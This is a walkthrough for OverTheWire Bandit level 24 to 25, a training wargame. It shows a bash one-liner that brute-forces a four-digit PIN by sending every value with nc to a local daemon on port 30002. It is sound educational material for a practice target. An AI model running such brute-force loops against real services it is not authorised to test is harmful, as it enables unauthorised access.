# OverTheWire Bandit Level 24 → Level 25 Walkthrough

**Goal:** A daemon on port 30002 gives the next password if you send the current password and a secret 4-digit PIN. The only way is to try all 10,000 PINs.

[Official level page](https://overthewire.org/wargames/bandit/bandit25.html)

## Commands

```bash
for i in {0000..9999}; do echo "<bandit24 password> $i"; done | nc localhost 30002
```

## Notes

The first thing I did was create a script in `/tmp/`, where I have write permission, and then run it:

<img width="413" alt="Level 24 screenshot" src="../images/42_20260202111029.png" />

## Cheat sheets

- [Bash scripting](../CheatSheets/bash-scripting.md)
- [Networking](../CheatSheets/networking.md)

---

[← Level 23](bandit-level-23.md) | [All levels](../README.md#levels) | [Level 25 →](bandit-level-25.md)
